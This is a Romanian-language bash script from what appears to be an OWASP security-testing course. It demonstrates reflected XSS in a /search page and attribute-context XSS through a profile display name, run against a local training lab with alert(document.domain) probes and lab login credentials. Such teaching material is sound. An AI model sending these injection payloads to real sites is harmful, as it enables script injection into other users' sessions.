#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 6 · Reflected XSS în /search și XSS în contextul de atribut (/profile)
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (alert(document.domain)); paginile „atacatorului” sunt servite de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'curl -s -G "$BASE/search" --data-urlencode '\''q=export'\'' | grep -A1 '\''Rezultate pentru'\'''
step 'curl -s -G "$BASE/search" --data-urlencode '\''q=<script>alert(document.domain)</script>'\'' | grep '\''Rezultate pentru'\'''
step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'curl -s -X PATCH "$BASE/api/v1/profile" -H "Authorization: Bearer $TOKEN" -H '\''Content-Type: application/json'\'' -d '\''{"displayName":"\"><img src=x onerror=alert(document.domain)>"}'\'' | jq -r '\''.displayName'\'''
step 'curl -s "$BASE/profile" -H "Authorization: Bearer $TOKEN" | grep -o '\''Nume afișat.*</label>'\'''
